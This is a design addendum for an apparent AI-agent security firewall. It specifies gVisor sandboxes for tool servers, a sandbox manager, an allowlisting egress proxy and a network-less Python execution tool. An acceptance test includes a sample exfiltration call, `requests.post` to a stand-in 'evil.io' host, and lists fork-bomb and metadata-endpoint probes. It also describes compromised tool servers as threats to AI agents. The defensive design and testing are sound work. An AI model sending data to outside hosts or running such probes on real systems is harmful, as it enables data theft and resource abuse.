# M4 Sandboxes — design addendum

Extends the main design (`2026-12-14-warden-design.md` §6.5 sandbox manager, §6.6 egress proxy) and
spec §16. Where this addendum and those differ, this addendum wins (user decisions, 2026-12-16).

## Why

Until M4 the network is not a boundary (ADR-0019) and tool servers run as ordinary long-lived
containers. M4 makes the sandbox and egress layers load-bearing: a compromised or rug-pulled tool
server, or hostile code given to `pyexec`, can reach only what its profile allows, for as long as
its run lasts, and every attempt to get out is logged and halts the run.

## Goals

- Warden-mode tool servers run under gVisor (`runsc`) only, one container per server per run.
- `pyexec`: run Python on provided data in a fresh, network-less sandbox per call.
- A Go egress proxy is the only route out of `tool-egress` sandboxes.
- The network split of ADR-0019: `core` internal, only the gateway on an internet-routable network.
- The eval harness refuses to report security numbers unless sandboxes run under `runsc`.

## Non-goals

- No eval runs (M6). No UI (M5). No real-internet tools: the fake Acme world stays the only world.
- Baseline mode (C0) is unchanged.

## User decisions

1. **Separate sandbox-manager service** owns the Docker socket. The firewall never sees the socket;
   it calls the manager's narrow, authenticated API. Reason: a compromised firewall must not be
   able to start arbitrary privileged containers.
2. **Per-run tool-server sandboxes** (spec §16.1): started on a run's first call to that server,
   destroyed at run end or after 15 minutes idle. `pyexec` is per call.
3. **pyexec image:** Python stdlib + pandas, numpy, matplotlib, pinned by digest.
4. **One branch** `feature/m4-sandboxes`, one final review.
5. **Baseline keeps today's long-lived compose tool containers**, used only by `mode=baseline`, so
   C0 stays comparable with M1. Warden mode never calls them.

## Design

### Sandbox manager (new Go service, `sandboxmgr`)

- Only service with `/var/run/docker.sock`. On `core` (internal) only; no published port.
- API (service token, caller must be `firewall`):
  `POST /v1/sandboxes {run_id, server, profile}` → `{sandbox_id, endpoint}`;
  `DELETE /v1/sandboxes/{id}`; `POST /v1/exec {profile: code-exec, image, inputs, code}` for
  pyexec; `GET /v1/sandboxes/{id}` stats.
- It starts only images listed in `tool_servers.image_digest` (plus the pinned pyexec image) and
  only with the hardening of spec §16: runtime from `sandbox_profiles.runtime`, non-root,
  `cap-drop ALL`, `no-new-privileges`, read-only rootfs, tmpfs, cpu/mem/pids limits, no host
  mounts, no Docker socket, no privileged mode. Requests cannot pass flags; the profile decides.
- Records `sandbox_executions`; reaps on run end, idle timeout, and at startup (orphans).

### Tool-server sandboxes

- Networks: a per-run tool network joined by the sandbox, the firewall and (for `tool-egress`) the
  egress proxy. `tool-readonly` sandboxes reach `mock-backend` only through that internal
  network; `tool-egress` sandboxes get `HTTPS_PROXY`/`HTTP_PROXY` pointing at the egress proxy
  with per-sandbox credentials and have no other route.
- The firewall's MCP client connects to the sandbox endpoint the manager returns (no more fixed
  `url` in annotations for warden mode). Rug-pull checks (`tools/list` hash vs pin) run on every
  sandbox start, as on M2's live check.
- The M2 per-call credential (`_meta.warden_credential`) is unchanged.

### Egress proxy (new Go service, `egress`)

Design §6.6 as written: CONNECT/HTTP forward proxy; per-sandbox allowlist fetched from the firewall
and cached; host and SNI checks; resolves DNS itself; denies private, loopback, link-local and
metadata ranges unless explicitly allowed; writes `egress_events`; a blocked attempt publishes to
Redis → firewall records `EGRESS_BLOCKED` security event and halts the run.
Allowlists point at fake-world hosts. A fake `evil.io` host joins the fake world so a blocked
exfiltration can be demonstrated without touching the real internet.

### pyexec

New tool server `pyexec.run(code, inputs[])`, high risk. Per call: inputs copied into a fresh
volume mounted read-only at `/in`, `/work` tmpfs 256 MB, `network_mode: none`, 1 CPU, 1 GB, 64 pids,
60 s. stdout, stderr and files under `/work/out` come back as values labelled with the join of the
inputs' labels (integrity min, confidentiality max, readers intersection).

### Network split (ADR-0019)

`core` becomes `internal: true`. New `llm-egress` network attached only to the gateway.
model-serving reaches host Ollama via `host-gateway` only. The firewall is never on an
internet-routable network. `toolnet` stays internal for the baseline containers.

### Runtime guard

Firewall `/readyz` reports `sandbox_runtime`. The eval harness refuses to publish security numbers
unless it is `runsc` (`WARDEN_DEV_ALLOW_RUNC=1` allows `runc` for development only).

## Acceptance (spec M4: "Sandbox suite passes")

A sandbox test suite, run live against the Colima stack:
- A tool sandbox cannot reach the internet, `169.254.169.254`, the host, `core` services, or
  another run's sandbox.
- `pyexec` with `requests.post("https://evil.io")` fails, nothing leaves, and the attempt is logged.
- A `tool-egress` sandbox reaching a non-allowlisted host → `egress_events` row, `EGRESS_BLOCKED`,
  run halted.
- Fork bomb, memory hog and infinite loop in `pyexec` are killed by pids/memory/time limits with
  `killed_reason` recorded.
- Writes outside tmpfs fail; the container runs as non-root with no capabilities.
- The manager refuses an unpinned image, a caller other than the firewall, and any extra flags.
- Sandboxes are gone after run end and after the idle timeout; orphans are reaped at startup.

## Further user decisions (builder check)

6. **pyexec data path:** the firewall reads the input values and streams the bytes through the
   manager's exec call into the sandbox's read-only input volume. The manager passes bytes through
   and never stores or logs them, and has no value-store access. Outputs return to the firewall,
   which stores them as labelled values.
7. **Manager has its own narrow DB role** (the first per-service role, a start on ADR-0021):
   SELECT on `tool_servers` and `sandbox_profiles`; INSERT/UPDATE on `sandbox_executions` only. It
   verifies pins itself, so a compromised firewall cannot make it run an unpinned image.
8. **LangSmith tracing is turned off** in the stack: after the split only the gateway can reach
   the internet. Host-side tools (`uv run …`, the eval harness) are unaffected.

## Builder calls (made by the controller; correct me if wrong)

- **Per-(run, server) networks:** the manager creates an internal network per run and tool
  server, attaches the sandbox and the firewall container (network connect), and also
  `mock-backend` for `tool-readonly` or the egress proxy for `tool-egress` (never both). Names
  resolve through Docker DNS aliases. Networks are removed at run end. Sandboxes of different
  runs or servers never share a network.
- **Fake internet:** a `fakenet` internal network holds the fake-world hosts the egress proxy may
  reach: `mock-backend` aliases for the egress tools' hosts, plus a fake `evil.io` that only
  records what it receives. The proxy is the only member that is also on per-run networks.
- **Allowlists** live in a new `tool_servers.egress_allowlist` column filled from the tool
  annotations (`egress_allowlist:`); the firewall is the source of truth and the proxy fetches
  them per sandbox. The manager mints a random per-sandbox proxy secret and registers only its
  hash with the firewall.
- **Failures:** sandbox start failure, manager down, or `runsc` missing → the call fails closed
  `SANDBOX_UNAVAILABLE` (infrastructure; not counted toward the halt). An egress block → the run
  halts (spec 12.2) and all of that run's sandboxes are destroyed. A rug-pull mismatch at sandbox
  start → the sandbox is destroyed and the definition quarantined (M2 behaviour).
- **Lifecycle:** the firewall calls DELETE at run end; the manager also reaps after 15 minutes
  idle and on startup (orphans).
- **Routing:** annotations keep `url` (baseline only) and add `image` + `profile` (warden mode).
  Same tool set in both modes. New `pyexec` annotation: executor `sandbox`, profile `code-exec`.
- **Images:** built locally by a `make images` target and pinned by local image ID
  (`sha256:…`); the target writes the IDs into `tool_servers.image_digest`. No registry pulls.
- **Runtime:** the manager refuses a non-`runsc` runtime unless `WARDEN_DEV_ALLOW_RUNC=1`;
  `/readyz` reports the runtime the manager actually uses and whether the daemon has `runsc`.
- **Auth:** the manager verifies the existing service-JWT scheme and accepts only `firewall`.
- **Tests:** unit tests with fakes in CI (no `runsc` there); the sandbox suite is live-only
  (`make test-sandbox`), running probes from inside real sandboxes (reach internet, metadata,
  host, `core`, another run's sandbox; fork bomb, memory hog, loop, write outside tmpfs).
  `killed_reason` ∈ `timeout | oom | pids | policy` (existing column).
- **Network split:** `llm-egress` is for the gateway only. Host-published ports keep working
  (port publishing doesn't need an external network). Images are built, not pulled, at run time.

## Left to the builder

Exact API field names, the per-run network naming scheme, idle-reaper interval, and how pinned
image digests are recorded at build time (`make` target that writes `tool_servers.image_digest`).
